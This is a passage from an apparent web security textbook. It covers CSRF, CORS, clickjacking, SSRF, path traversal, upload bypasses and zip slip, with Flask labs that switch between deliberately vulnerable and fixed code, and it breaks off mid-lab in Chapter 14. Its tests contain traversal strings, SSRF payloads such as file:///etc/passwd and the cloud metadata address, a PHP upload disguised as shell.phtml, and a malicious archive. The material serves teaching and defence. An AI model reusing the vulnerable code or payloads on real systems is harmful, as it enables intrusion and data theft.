A wildcard `Access-Control-Allow-Origin: *` cannot be combined with credentials; browsers refuse. That is why vulnerable servers reflect the origin instead.

### 11.4 Clickjacking

Clickjacking frames the target site invisibly inside the attacker's page and positions a button the victim is tricked into clicking, such as "Delete account" hidden under "Claim your prize". It works when the target lets other origins frame it. The fix is a response header that forbids framing: `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`), with `X-Frame-Options: DENY` for older browsers.

### 11.5 Lab: forged email change, leaky CORS and framing

The Chapter 11 lab has a session login, an email-change form, and a JSON endpoint that returns account data, including an API key.

```python
"""Chapter 11 lab: cross-site request forgery, CORS misconfiguration, clickjacking."""
import hmac
import secrets

from flask import Flask, abort, jsonify, make_response, request, session

TRUSTED_ORIGINS = {"https://shop.example", "https://admin.shop.example"}


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    app.secret_key = secrets.token_bytes(32)
    app.config.update(SESSION_COOKIE_SAMESITE="Lax" if secure else None,
                      SESSION_COOKIE_HTTPONLY=True)
    emails = {"alice": "alice@shop.example"}

    @app.post("/login")
    def login():
        session["user"] = request.form["username"]
        session["csrf"] = secrets.token_urlsafe(32)
        return jsonify(csrf=session["csrf"])

    @app.post("/account/email")
    def change_email():
        if "user" not in session:
            abort(401)
        if secure:
            # FIX: a per-session secret token that a cross-site page cannot read.
            sent = request.form.get("csrf", "")
            if not hmac.compare_digest(sent, session.get("csrf", "")):
                abort(403)
        emails[session["user"]] = request.form["email"]
        return jsonify(email=emails[session["user"]])

    @app.get("/api/account")
    def account():
        if "user" not in session:
            abort(401)
        resp = make_response(jsonify(user=session["user"], email=emails[session["user"]],
                                     api_key="lab-api-key-1234"))
        origin = request.headers.get("Origin")
        if origin:
            if not secure:
                # VULNERABLE: reflects any origin and allows credentials.
                resp.headers["Access-Control-Allow-Origin"] = origin
                resp.headers["Access-Control-Allow-Credentials"] = "true"
            elif origin in TRUSTED_ORIGINS:
                # FIX: an exact-match allowlist of trusted origins.
                resp.headers["Access-Control-Allow-Origin"] = origin
                resp.headers["Access-Control-Allow-Credentials"] = "true"
        resp.headers["Vary"] = "Origin"  # the answer depends on Origin, so say so on every response
        return resp

    @app.after_request
    def frame_protection(resp):
        if secure:
            # FIX for clickjacking: forbid other sites from framing our pages.
            resp.headers["Content-Security-Policy"] = "frame-ancestors 'none'"
            resp.headers["X-Frame-Options"] = "DENY"
        return resp

    return app
```

```python
from labs.csrf_cors import create_app


def logged_in(secure):
    client = create_app(secure).test_client()
    token = client.post("/login", data={"username": "alice"}).get_json()["csrf"]
    return client, token


def test_csrf_changes_email_without_a_token():
    # The forged form on the attacker's page has no way to know the token.
    vulnerable, _ = logged_in(False)
    resp = vulnerable.post("/account/email", data={"email": "attacker@evil.example"})
    assert resp.get_json()["email"] == "attacker@evil.example"

    fixed, token = logged_in(True)
    assert fixed.post("/account/email", data={"email": "attacker@evil.example"}).status_code == 403
    ok = fixed.post("/account/email", data={"email": "new@shop.example", "csrf": token})
    assert ok.get_json()["email"] == "new@shop.example"


def test_fixed_session_cookie_is_samesite_lax():
    client = create_app(True).test_client()
    header = client.post("/login", data={"username": "alice"}).headers["Set-Cookie"]
    assert "SameSite=Lax" in header


def test_cors_reflection_lets_any_site_read_private_data():
    vulnerable, _ = logged_in(False)
    resp = vulnerable.get("/api/account", headers={"Origin": "https://evil.example"})
    assert resp.headers["Access-Control-Allow-Origin"] == "https://evil.example"
    assert resp.headers["Access-Control-Allow-Credentials"] == "true"

    fixed, _ = logged_in(True)
    resp = fixed.get("/api/account", headers={"Origin": "https://evil.example"})
    assert "Access-Control-Allow-Origin" not in resp.headers
    resp = fixed.get("/api/account", headers={"Origin": "https://shop.example"})
    assert resp.headers["Access-Control-Allow-Origin"] == "https://shop.example"


def test_frame_protection_headers():
    fixed = create_app(True).test_client()
    resp = fixed.post("/login", data={"username": "alice"})
    assert resp.headers["X-Frame-Options"] == "DENY"
    assert "frame-ancestors 'none'" in resp.headers["Content-Security-Policy"]
    vulnerable = create_app(False).test_client()
    assert "X-Frame-Options" not in vulnerable.post("/login", data={"username": "alice"}).headers


def test_vary_origin_is_sent_even_without_an_origin_header():
    fixed, _ = logged_in(True)
    # Flask adds "Cookie" too, because the response depends on the session.
    assert "Origin" in fixed.get("/api/account").headers["Vary"]
```

1. **CSRF.** A request without a token changes the email in the vulnerable version. The forged form cannot include the token because the attacker's page cannot read it. The fixed version demands a per-session token, compared in constant time, and sets `SameSite=Lax` on the session cookie as a second layer.
2. **CORS.** The vulnerable endpoint reflects `https://evil.example` and allows credentials, so the `fetch` in Section 11.3 would read Alice's API key from any website she visits. The fixed version allows only exact matches from a fixed list. The endpoint sends `Vary: Origin` on every response so caches never serve one origin's answer to another; Flask adds `Cookie` to the same header because the response depends on the session. The last test checks it.
3. **Framing.** The fixed version sends both anti-framing headers on every response.

### 11.6 Practice targets

- **DVWA:** the CSRF page changes the admin's password with a `GET` request at Low. Build a page in your lab that triggers it. Higher levels check the `Referer` header and then require a token; at High, combine it with the XSS pages.
- **Web Security Academy:** the CSRF topic covers token-validation flaws, `SameSite` bypasses and `Referer` checks; the CORS topic covers origin reflection, trusted `null` and trusted insecure subdomains; the clickjacking topic covers framed forms and multi-step attacks ([CSRF labs](https://portswigger.net/web-security/csrf), [CORS labs](https://portswigger.net/web-security/cors), [clickjacking labs](https://portswigger.net/web-security/clickjacking)).

### 11.7 The fixes in summary

- **CSRF:** use your framework's built-in CSRF protection (synchronizer tokens tied to the session), set `SameSite=Lax` or `Strict` on session cookies, never change state with `GET`, and consider rejecting cross-site requests using the `Origin` header or the `Sec-Fetch-Site` fetch-metadata header. The OWASP CSRF Prevention Cheat Sheet details each option ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)).
- **CORS:** allow only an exact, fixed list of origins, never reflect, never trust `null`, send `Vary: Origin`, and do not enable credentials unless you need them.
- **Clickjacking:** send `frame-ancestors` in the CSP, plus `X-Frame-Options`, on every response.

### 11.8 Exercises

1. Save the HTML in Section 11.1 as a file, open it in your test browser while logged in to the vulnerable lab (`python run_lab.py csrf_cors`), and confirm the email changes. Then repeat against `--secure`. (You will need to log in first with `curl` or Repeater and copy the session cookie into the browser. The vulnerable lab sets no `SameSite` attribute, so Chromium-based browsers, including Burp's, treat the cookie as `Lax`: submit the page within two minutes of setting the cookie, or use Firefox.)
2. Write a CORS origin check in Python that accepts `https://shop.example` and any `https://<name>.shop.example` subdomain, and rejects the two broken-matching examples in Section 11.3. (Trusting every subdomain is safe only if every subdomain is trusted and free of XSS; Section 11.3 lists it as a common mistake for that reason.)
3. Why does the fixed lab compare CSRF tokens with `hmac.compare_digest`?
4. A site's session cookie has `SameSite=Lax` and its "delete account" action is `GET /account/delete?confirm=yes`. Is it vulnerable to CSRF? Explain.
5. Build a clickjacking proof of concept page that frames the vulnerable lab's `/api/account` page at 50% opacity, and confirm the fixed version refuses to be framed. (The lab has no clickable form, so this only shows whether framing is allowed.)

## Chapter 12: Server-side request forgery

Server-side request forgery (SSRF) makes the server send a request to a destination the attacker chooses. Because the request comes from inside the network, it can reach things the attacker cannot: internal admin panels, databases with no password, and the cloud metadata service that hands out the server's own credentials. The OWASP Top 10:2025 counts SSRF under Broken Access Control, and the OWASP API Security Top 10 lists it as API7:2023.

### 12.1 Where it hides

Any feature that fetches a URL on the user's behalf is a candidate:

- link previews and "import from URL" features;
- webhooks, where users register a URL the server will call;
- image or avatar upload by URL;
- PDF and screenshot generators that render user-supplied HTML, which can contain `<img>` or `<iframe>` tags pointing anywhere;
- XML parsers resolving external entities (Chapter 7) and SVG processing;
- integrations that accept a server address, such as "connect your own SMTP server".

Also look for less obvious inputs: a `Referer` header that an analytics back end fetches, or a hostname in a JSON field that a microservice calls.

### 12.2 What an attacker reaches

1. **Loopback and internal services.** `http://127.0.0.1:8080/admin`, `http://10.0.0.5:9200/` (an internal search cluster), or Redis on port 6379. Services that assume "only trusted machines can reach me" often have no authentication at all.
2. **Cloud metadata services** at the link-local address `169.254.169.254`. On a cloud server, this endpoint describes the instance and can issue temporary credentials for its role. Version 2 of the AWS Instance Metadata Service requires a session token obtained with a `PUT` request and a special header, which ordinary SSRF through a `GET`-only fetcher cannot supply ([AWS documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)). Google Cloud and Azure require a custom request header for the same reason.
3. **Port and network mapping.** Even when responses are not shown, timing and error differences reveal which internal hosts and ports exist.
4. **Other protocols.** Some fetchers accept `file://`, `gopher://` or `dict://` URLs, which can read local files or speak raw protocols to internal services.

In **blind SSRF** the response never comes back to you. You confirm it by pointing the server at a host you control and watching for the connection; Burp Collaborator provides such a host for Professional users, and in a lab you can run a listener yourself.

### 12.3 Why filters fail

Blocklists of strings like `localhost` and `127.0.0.1` fail because one address has many spellings, and because the name you check is not always where the request goes:

- **Alternative encodings.** `127.0.0.1` can be written `2130706433` (decimal), `0x7f000001` (hex), `0177.0.0.1` (octal), `127.1` or `[::ffff:127.0.0.1]`.
- **DNS names that resolve internally.** Any domain whose DNS record points to `127.0.0.1` passes a string check.
- **Redirects.** The server fetches a harmless public URL that answers with a `302` redirect to an internal address.
- **DNS rebinding.** The domain resolves to a public IP when the application checks it and to an internal IP a moment later when it connects.
- **URL parser disagreements.** `http://public.example@127.0.0.1/` contains user information before the `@`, and different libraries split such URLs differently.

### 12.4 Lab: a link preview that fetches anything

The Chapter 12 lab has a `/preview` endpoint that fetches a URL and returns the start of the page. The test starts a stand-in "internal admin panel" on a random loopback port to show what an attacker could reach.

```python
"""Chapter 12 lab: server-side request forgery in a "link preview" feature."""
import ipaddress
import socket
import urllib.error
import urllib.request
from urllib.parse import urlsplit

from flask import Flask, jsonify, request

ALLOWED_SCHEMES = {"http", "https"}


class _NoRedirects(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None  # a redirect could point at an internal address we never checked


def _is_public(ip: str) -> bool:
    addr = ipaddress.ip_address(ip)
    return addr.is_global and not addr.is_multicast


def check_url(url: str) -> str:
    """Return the IP to connect to, or raise ValueError if the URL is not allowed."""
    parts = urlsplit(url)
    if parts.scheme not in ALLOWED_SCHEMES or not parts.hostname:
        raise ValueError("only http and https URLs with a host name are allowed")
    infos = socket.getaddrinfo(parts.hostname, parts.port or 80, proto=socket.IPPROTO_TCP)
    ips = {info[4][0] for info in infos}
    if not ips or not all(_is_public(ip) for ip in ips):
        raise ValueError("that address is not allowed")
    return sorted(ips)[0]


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)

    @app.get("/preview")
    def preview():
        url = request.args.get("url", "")
        if secure:
            try:
                check_url(url)
            except (ValueError, OSError) as exc:
                return jsonify(error=str(exc)), 400
            # In production, also connect to the checked IP (not the name again) to
            # defeat DNS rebinding, and run fetchers in a network zone that cannot
            # reach internal services at all.
            opener = urllib.request.build_opener(_NoRedirects)
        else:
            opener = urllib.request.build_opener()  # VULNERABLE: fetches anything
        try:
            with opener.open(url, timeout=3) as resp:
                body = resp.read(2000).decode("utf-8", "replace")
        except (urllib.error.URLError, ValueError) as exc:
            return jsonify(error=str(exc)), 502
        return jsonify(title=body[:200])

    return app
```

```python
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from labs.ssrf import check_url, create_app


class InternalAdmin(BaseHTTPRequestHandler):
    """Stands in for an internal service that trusts anything on the local network."""
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"INTERNAL ADMIN PANEL: db_password=lab-only")

    def log_message(self, *args):
        pass


@pytest.fixture
def internal_service():
    server = HTTPServer(("127.0.0.1", 0), InternalAdmin)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield f"http://127.0.0.1:{server.server_port}/"
    server.shutdown()


def test_ssrf_reaches_an_internal_service(internal_service):
    vulnerable = create_app(secure=False).test_client()
    resp = vulnerable.get("/preview", query_string={"url": internal_service})
    assert "INTERNAL ADMIN PANEL" in resp.get_json()["title"]

    fixed = create_app(secure=True).test_client()
    resp = fixed.get("/preview", query_string={"url": internal_service})
    assert resp.status_code == 400


@pytest.mark.parametrize("url", [
    "http://127.0.0.1/", "http://localhost/", "http://[::1]/",
    "http://169.254.169.254/latest/meta-data/",   # cloud metadata address
    "http://10.0.0.5/", "http://192.168.1.1/",
    "http://2130706433/",                         # 127.0.0.1 written as one decimal number
    "http://0x7f000001/",                         # ... and in hex
    "file:///etc/passwd", "gopher://127.0.0.1:6379/",
])
def test_filter_blocks_internal_and_odd_urls(url):
    with pytest.raises((ValueError, OSError)):
        check_url(url)


def test_naive_string_blocklists_are_easy_to_bypass():
    def naive_check(url):
        return "127.0.0.1" not in url and "localhost" not in url
    assert naive_check("http://2130706433/")      # passes the naive check ...
    with pytest.raises(ValueError):               # ... but the real check resolves it
        check_url("http://2130706433/")
```

1. **Reaching an internal service.** The vulnerable endpoint fetches `http://127.0.0.1:<port>/` and returns the internal panel's secret. The fixed endpoint refuses it.
2. **A battery of blocked URLs.** The parametrised test checks loopback in three forms, the metadata address, two private ranges, decimal and hex encodings of `127.0.0.1`, and the `file://` and `gopher://` schemes. The fix catches them all because it does not inspect the string. It resolves the host name to IP addresses and uses Python's `ipaddress` module to allow only globally routable ones.
3. **Why naive filters fail.** The last test shows a string-based check accepting `http://2130706433/`, which the real check rejects.

The fixed version also disables redirects. Its comments note what the lab cannot show: a production fetcher should connect to the IP it just checked, not resolve the name again, to defeat DNS rebinding.

### 12.5 Practice targets

- **Juice Shop:** has an SSRF challenge, rated hard, that requires finding a feature where the server fetches a URL you supply.
- **Web Security Academy:** the SSRF topic starts with basic attacks against the local server and other back-end systems, then filter bypasses (blocklists, allowlists, open redirects) and blind SSRF ([SSRF labs](https://portswigger.net/web-security/ssrf)).

### 12.6 The fix: allowlists and network design

1. **Allowlist destinations when you can.** A webhook feature for a known set of partners, or an image fetcher for your own CDN, should accept only those hosts.
2. **When arbitrary URLs are a feature, validate the resolved address.** Allow only `http` and `https`, resolve the name, reject any non-public address (loopback, private, link-local, multicast, reserved, and their IPv6 equivalents), connect to the checked address, and do not follow redirects without checking each hop.
3. **Isolate the fetcher.** Run URL-fetching code in a network zone with egress rules that cannot reach internal services or the metadata address. This defence holds even when the validation code has a bug.
4. **Harden cloud metadata.** Require IMDSv2 on AWS, and give instances only the permissions they need.
5. **Do not return raw responses.** A link preview needs a title and an image URL, not the full body of whatever was fetched.

The OWASP SSRF Prevention Cheat Sheet walks through both the allowlist and the validation cases ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)).

### 12.7 Exercises

1. Add three more URLs to the lab's blocked-URL test that point at loopback or private space in forms not already listed. Confirm the fixed `check_url` rejects them.
2. Write a tiny server in your lab that answers every request with a `302` redirect to the internal service from the test. Show that the vulnerable endpoint follows it and the fixed one does not.
3. Explain DNS rebinding to a developer and why connecting to the checked IP defeats it.
4. A PDF invoice generator renders HTML that includes the customer's company name. How could that lead to SSRF, and how would you test it safely in a lab?
5. Why does network-level egress filtering protect an application even if `check_url` has a bug?

## Chapter 13: File uploads and path traversal

Features that read and write files sit right on the boundary between the web application and the operating system. A file name taken from a request can walk out of its folder, an uploaded file can turn out to be code the server runs, and an archive can write files anywhere it likes. This chapter covers path traversal, file inclusion, unrestricted uploads and archive extraction.

### 13.1 Path traversal

Path traversal (also called directory traversal) happens when an application builds a file path from user input and the input contains `../` sequences that climb out of the intended folder:

```text
GET /download?file=../../../../etc/passwd
```

Filters that remove `../` or block slashes are often bypassed with encodings and variations: `..%2f`, double encoding `%252e%252e%252f`, `....//` (which becomes `../` once the inner `../` is stripped), backslashes on Windows servers, or an absolute path such as `/etc/passwd` that ignores the base folder entirely. In Python, `Path("docs") / "/etc/passwd"` is simply `/etc/passwd`, and the same is true of `os.path.join`.

The impact is reading, and sometimes writing, files the server can access: configuration with database passwords, source code, private keys, or other users' uploads.

### 13.2 File inclusion

In PHP applications, `include($_GET['page'])` is path traversal with a worse ending: the included file is executed as PHP. Local file inclusion (LFI) reads or runs files already on the server; remote file inclusion (RFI), now rare because PHP disables remote includes by default, runs code fetched from another server. DVWA's File Inclusion page demonstrates both.

### 13.3 Unrestricted file upload

Upload features go wrong in several ways:

- **Executable uploads.** If an uploaded file lands in a folder the web server serves and executes, such as a PHP application's web root, uploading a script gives the attacker code execution. Denylists of extensions fail because servers execute more extensions than developers remember: `.phtml`, `.php5`, `.phar` and others, depending on configuration.
- **Trusting the client.** The `Content-Type` header of an upload and the file's name are both chosen by the client. Changing `application/x-php` to `image/png` in Burp costs nothing.
- **Client-chosen paths.** Using the uploaded file's own name as its storage path allows path traversal through the file name and overwriting other files.
- **Stored XSS through files.** An uploaded `.html` or `.svg` file served from the main domain runs script in the site's origin when opened.
- **Resource exhaustion.** Huge files, or "decompression bombs" that expand enormously, consume disk and memory.
- **Parser exploits.** Image, document and video libraries have had serious vulnerabilities; processing untrusted files is itself a risk.

### 13.4 Zip slip

Archive formats store each member's path. A malicious archive contains members named `../../something`, and a naive extractor writes them outside the destination folder, overwriting configuration or code. The issue was catalogued across many libraries in 2018 under the name Zip Slip ([Snyk research](https://security.snyk.io/research/zip-slip-vulnerability)). Python's `zipfile.extractall` sanitises member names, but code that loops over members and writes them itself, as many importers do, must check each path.

### 13.5 Lab: traversal, a bypassable upload filter and zip slip

The Chapter 13 lab takes a storage folder so each test gets a fresh temporary directory. It has a document download, an avatar upload and a zip import.

```python
"""Chapter 13 lab: path traversal, unrestricted file upload and zip slip."""
import secrets
import zipfile
from pathlib import Path

from flask import Flask, abort, jsonify, request, send_file

ALLOWED_UPLOADS = {".png": b"\x89PNG\r\n\x1a\n", ".jpg": b"\xff\xd8\xff"}


def create_app(storage: Path, secure: bool = False) -> Flask:
    app = Flask(__name__)
    docs = storage / "docs"
    uploads = storage / "uploads"
    docs.mkdir(parents=True, exist_ok=True)
    uploads.mkdir(parents=True, exist_ok=True)
    (docs / "manual.txt").write_text("How to use the product.")

    @app.get("/download")
    def download():
        name = request.args.get("file", "")
        if secure:
            # FIX: resolve the final path and require it to stay inside docs/.
            target = (docs / name).resolve()
            if not target.is_relative_to(docs.resolve()) or not target.is_file():
                abort(404)
        else:
            target = docs / name  # VULNERABLE: "../" walks out of the folder
            if not target.is_file():
                abort(404)
        return send_file(target)

    @app.post("/avatar")
    def avatar():
        f = request.files["file"]
        if secure:
            ext = Path(f.filename or "").suffix.lower()
            head = f.stream.read(8)
            f.stream.seek(0)
            # FIX: allowlist the extension AND check the file's magic bytes,
            # then store it under a random name we choose.
            if ext not in ALLOWED_UPLOADS or not head.startswith(ALLOWED_UPLOADS[ext]):
                return jsonify(error="only PNG or JPEG images"), 400
            name = secrets.token_hex(16) + ext
        else:
            # VULNERABLE: a denylist that checks only the last extension, and the
            # client's own file name is used as the path.
            if (f.filename or "").lower().endswith((".php", ".exe")):
                return jsonify(error="forbidden type"), 400
            name = f.filename
        dest = uploads / name
        if secure and not dest.resolve().is_relative_to(uploads.resolve()):
            abort(400)
        f.save(dest)
        return jsonify(saved=name)

    @app.post("/import-zip")
    def import_zip():
        out = storage / "imported"
        out.mkdir(exist_ok=True)
        with zipfile.ZipFile(request.files["archive"].stream) as zf:
            if secure:
                # FIX: check every entry before extracting anything.
                for member in zf.infolist():
                    if not (out / member.filename).resolve().is_relative_to(out.resolve()):
                        return jsonify(error=f"unsafe path in archive: {member.filename}"), 400
            for member in zf.infolist():
                target = (out / member.filename).resolve()
                if not member.is_dir():
                    # VULNERABLE when not secure: entries like ../../x land outside out/.
                    target.parent.mkdir(parents=True, exist_ok=True)
                    target.write_bytes(zf.read(member))
        return jsonify(ok=True)

    return app
```

```python
import io
import zipfile

from labs.files import create_app


def test_path_traversal_reads_files_outside_the_folder(tmp_path):
    (tmp_path / "config.ini").write_text("db_password=lab-only")
    vulnerable = create_app(tmp_path, secure=False).test_client()
    assert vulnerable.get("/download?file=../config.ini").data == b"db_password=lab-only"

    fixed = create_app(tmp_path, secure=True).test_client()
    assert fixed.get("/download?file=../config.ini").status_code == 404
    assert fixed.get("/download?file=manual.txt").status_code == 200


def test_denylist_upload_bypass_and_client_chosen_path(tmp_path):
    vulnerable = create_app(tmp_path, secure=False).test_client()
    # .phtml is not on the denylist but many PHP servers execute it.
    resp = vulnerable.post("/avatar", data={"file": (io.BytesIO(b"<?php echo 1; ?>"), "shell.phtml")})
    assert resp.get_json()["saved"] == "shell.phtml"
    # The client's file name decides where the file goes.
    vulnerable.post("/avatar", data={"file": (io.BytesIO(b"x"), "../docs/manual.txt")})
    assert (tmp_path / "docs" / "manual.txt").read_bytes() == b"x"

    fixed = create_app(tmp_path, secure=True).test_client()
    assert fixed.post("/avatar", data={"file": (io.BytesIO(b"<?php ?>"), "shell.phtml")}).status_code == 400
    # A script renamed to .png fails the magic-byte check.
    assert fixed.post("/avatar", data={"file": (io.BytesIO(b"<?php ?>"), "cat.png")}).status_code == 400
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16
    saved = fixed.post("/avatar", data={"file": (io.BytesIO(png), "../../cat.png")}).get_json()["saved"]
    assert saved.endswith(".png") and "/" not in saved and len(saved) == 36


def evil_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("readme.txt", "hello")
        zf.writestr("../../escaped.txt", "written outside the target folder")
    buf.seek(0)
    return buf


def test_zip_slip(tmp_path):
    store = tmp_path / "store"
    vulnerable = create_app(store, secure=False).test_client()
    vulnerable.post("/import-zip", data={"archive": (evil_zip(), "a.zip")})
    assert (tmp_path / "escaped.txt").exists()

    (tmp_path / "escaped.txt").unlink()
    fixed = create_app(store, secure=True).test_client()
    assert fixed.post("/import-zip", data={"archive": (evil_zip(), "a.zip")}).status_code == 400
    assert not (tmp_path / "escaped.txt").exists()


def test_fixed_zip_import_writes_nothing_from_a_bad_archive(tmp_path):
    fixed = create_app(tmp_path, secure=True).test_client()
    fixed.post("/import-zip", data={"archive": (evil_zip(), "a.zip")})
    assert not (tmp_path / "imported" / "readme.txt").exists()
```

1. **Traversal.** `../config.ini` walks out of `docs/` and reads a file next to it. The fix resolves the final path, following any `..` and symbolic links, and requires it to sit inside the documents folder.
2. **Upload bypass.** The denylist blocks `.php` but not `.phtml`. Worse, the client's own file name decides the storage path, so `../docs/manual.txt` overwrites the manual. The fix allowlists two image extensions, checks the file's first bytes against the expected signature (the "magic bytes"), and stores the file under a random name the server chooses.
3. **Zip slip.** An archive member named `../../escaped.txt` lands outside the import folder. The fix checks every member before extracting anything, so a bad archive writes nothing at all, which the last test confirms.

### 13.6 Practice targets

- **DVWA:** the File Inclusion page takes a `page` parameter; at Low it includes anything, at Medium it strips `../` and `http://` once (try the nested `....//` trick), and at High it requires the value to start with `file`. The File Upload page accepts a PHP file at Low, checks the client-supplied `Content-Type` at Medium, and checks the extension and image size at High.
- **Juice Shop:** has challenges for uploading files of a forbidden type and size, which teach you that its checks happen only in the browser, and for downloading confidential files from its `/ftp` folder, where a file-extension filter falls to an encoded null byte.
- **Web Security Academy:** the path traversal and file upload topics, including web shell upload through content-type restriction bypass, path traversal in the file name, and obfuscated extensions ([path traversal labs](https://portswigger.net/web-security/file-path-traversal), [file upload labs](https://portswigger.net/web-security/file-upload)).

### 13.7 The fixes in summary

- **Do not build paths from user input.** Map an ID to a file the server controls: `/download?id=7` looks up the stored path in a database. If a name must be used, resolve the path and check it stays inside the base folder.
- **Store uploads outside the web root,** ideally in object storage served from a separate domain, so nothing uploaded can ever run as code or as script in your origin.
- **Name files yourself** with random identifiers, and keep the original name only as metadata.
- **Allowlist types and check content.** Check extension and magic bytes, and for images consider re-encoding them, which removes embedded payloads.
- **Serve user files safely** with `Content-Disposition: attachment` for downloads, an accurate `Content-Type`, and `X-Content-Type-Options: nosniff` so browsers do not guess.
- **Limit size** at the web server and in the application, and limit total expanded size when extracting archives.
- **Validate every archive member** before writing anything, and refuse symbolic links inside archives.

The OWASP File Upload Cheat Sheet adds malware scanning and authentication considerations ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)).

### 13.8 Exercises

1. Try these against the vulnerable and fixed `/download` endpoints in the lab: an absolute path to the config file, `docs/../../config.ini` with the `docs/` prefix, and a URL-encoded `..%2Fconfig.ini`. Which work against the vulnerable version, and why does URL encoding make no difference in a query parameter?
2. Change the fixed avatar upload to also reject files larger than 2 MB, and write a test.
3. Why does checking magic bytes alone not make an upload safe if files are stored in a PHP web root? Describe a polyglot file in one sentence.
4. Write a short Python function `safe_join(base, name)` that returns a path inside `base` or raises `ValueError`, and test it with three traversal attempts.
5. An application lets users upload SVG profile pictures and serves them from `https://shop.example/avatars/`. What is the risk, and what are two fixes?

## Chapter 14: Misconfiguration, components, cryptography and integrity

The earlier chapters covered flaws with a clear payload. This chapter gathers the remaining OWASP Top 10:2025 categories, which are more about how an application is built, configured and run: Security Misconfiguration (A02), Software Supply Chain Failures (A03), Cryptographic Failures (A04), Insecure Design (A06), Software or Data Integrity Failures (A08), Security Logging and Alerting Failures (A09) and Mishandling of Exceptional Conditions (A10). Testers find these by looking carefully at what the application reveals, rather than by injecting.

### 14.1 Security misconfiguration (A02)

Misconfiguration rose to second place in the 2025 list. Typical findings:

- **Debug features in production.** Stack traces with file paths and library versions; framework debug pages; Flask or Django debug mode, whose interactive debugger can run code.
- **Default credentials** on admin panels, databases and dashboards.
- **Exposed files.** `/.git/` folders that let anyone reconstruct the source code, backup files like `config.php.bak`, `.env` files with secrets, directory listings.
- **Open cloud storage.** Buckets or containers readable, or worse writable, by anyone.
- **Missing security headers.** `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff` and frame protection (Chapters 8 and 11).
- **Unneeded features.** Sample apps, status pages such as `/server-status`, verbose `OPTIONS` responses, and HTTP methods the app does not use.

When reporting misconfiguration, show impact. "The `Server` header reveals nginx" is rarely worth a report on its own; "`/.git/` is exposed and I recovered the database password from the source" is critical. Most programs list low-impact items, such as missing headers without a demonstrated exploit, as out of scope or informational.

### 14.2 Software supply chain failures (A03)

Applications are mostly other people's code: frameworks, libraries, front-end packages and container images. A03 broadens the 2021 category Vulnerable and Outdated Components to cover the whole supply chain, including compromised packages and build systems.

As a tester you will mostly see the old-fashioned version: a component with a public vulnerability. Clues to versions come from headers, JavaScript file names (`jquery-1.8.3.min.js`), error pages and default files. A known CVE in a detected version is a lead, not a finding: show that the vulnerable function is reachable and exploitable in this application. Programs receive many reports that only list versions, and most of them close those reports as informational.

For developers, the fixes are a software bill of materials (SBOM), dependency scanning in continuous integration (Dependabot, `npm audit`, `pip-audit`, OWASP Dependency-Check), pinned and verified dependencies, and a habit of applying updates quickly.

### 14.3 Cryptographic failures (A04)

- Sensitive data sent over plain HTTP, or HTTPS without `Strict-Transport-Security`, which leaves the first request open to downgrade.
- Passwords hashed with fast algorithms (Chapter 10) or encrypted reversibly.
- Secrets in front-end code: API keys, signing keys or credentials in JavaScript bundles and mobile apps.
- Predictable "random" values, such as tokens from `Math.random()` or Python's `random` module instead of a cryptographically secure generator.
- Home-made crypto, ECB mode (which leaks patterns), and unauthenticated encryption that lets attackers flip bits in ciphertext.

The fix is to use well-reviewed libraries with safe defaults, TLS everywhere, and a secure random generator for anything security-relevant.

### 14.4 Insecure design (A06)

Some flaws are not bugs in code but missing controls in the design: a password reset that relies on security questions anyone can research, a referral scheme with no limit on self-referral, a checkout that trusts the price sent by the browser. No amount of careful coding fixes a design that never considered abuse. Threat modelling during design, asking "how would someone misuse this?", is the defence. Chapter 15 covers the business logic flaws that insecure design produces.

### 14.5 Software or data integrity failures (A08)

This category covers code and data that the application trusts without checking where it came from: unsigned software updates, CI/CD pipelines anyone can modify, scripts loaded from a CDN without integrity checks, and **insecure deserialization**. Serialization formats such as Python's `pickle`, Java's native serialization, PHP's `unserialize` and .NET's `BinaryFormatter` can reconstruct arbitrary objects. Given attacker-controlled input, they let an attacker tamper with object fields and often run code, because reconstructing certain objects calls methods along the way. Look for Base64 blobs in cookies and parameters that decode to serialized objects: Java's start with `rO0` in Base64, PHP's look like `O:4:"User":2:{...}`, and Python pickles often start with `gA` in Base64 (the `\x80` protocol marker).

### 14.6 Logging and alerting failures (A09)

Testers cannot usually see logs, but the absence of logging and alerting is why breaches go unnoticed for months. Applications should log authentication events, access control failures, input validation failures and high-value transactions, with enough context to investigate, and should alert someone when patterns look like an attack. Logs must not contain passwords, tokens or full card numbers, and user input written to logs must be encoded so attackers cannot forge log lines with injected newlines.

### 14.7 Mishandling of exceptional conditions (A10)

New in 2025, this category covers what happens when things go wrong: errors that leak internal details, and logic that **fails open**, granting access or approving an action when a check throws an exception instead of returning an answer. Testers provoke exceptional conditions by sending missing fields, wrong types, huge values, malformed JSON and unexpected encodings, then watching for stack traces, inconsistent states and decisions that should have been refused.

### 14.8 Lab: a pickled cookie and a check that fails open

The Chapter 14 lab stores user preferences in a cookie, first as a pickled Python object and then as signed JSON, and approves orders using a risk check that can throw an exception.

```python
"""Chapter 14 lab: untrusted deserialization, tampered cookies and failing open."""
import base64
import json
import pickle

from flask import Flask, abort, jsonify, make_response, request
from itsdangerous import BadSignature, URLSafeSerializer

SECRET = "lab-signing-key-change-me-in-real-apps-0123456789"


class Prefs:
    def __init__(self, theme="light", is_admin=False):
        self.theme = theme
        self.is_admin = is_admin


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    signer = URLSafeSerializer(SECRET, salt="prefs")
    audit_log: list[str] = []
    app.config["audit_log"] = audit_log

    @app.get("/prefs/save")
    def save():
        resp = make_response(jsonify(ok=True))
        if secure:
